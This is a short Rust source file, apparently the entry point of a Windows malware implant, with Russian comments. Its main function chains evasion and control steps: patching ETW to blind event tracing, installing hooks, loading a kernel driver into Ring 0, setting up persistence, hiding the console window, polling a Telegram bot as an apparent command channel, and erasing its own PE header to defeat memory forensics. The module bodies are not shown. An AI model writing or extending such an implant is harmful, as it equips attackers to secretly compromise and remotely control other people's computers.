mod etw;
mod persist;
mod protect;
mod telegram;
mod defense;
mod loader; // <-- Добавили лоадер

use std::thread;
use std::time::Duration;

fn main() {
    unsafe {
        etw::patch_etw();
        protect::install_hooks();
        defense::setup_defense();
        
        // Загружаем драйвер в Ring 0
        loader::load_driver(); 
    }

    persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { ShowWindow(hwnd, SW_HIDE); }
    }

    thread::spawn(|| {
        telegram::poll_bot();
    });

    unsafe { defense::erase_pe_header(); }

    loop {
        thread::sleep(Duration::from_secs(60));
    }
}
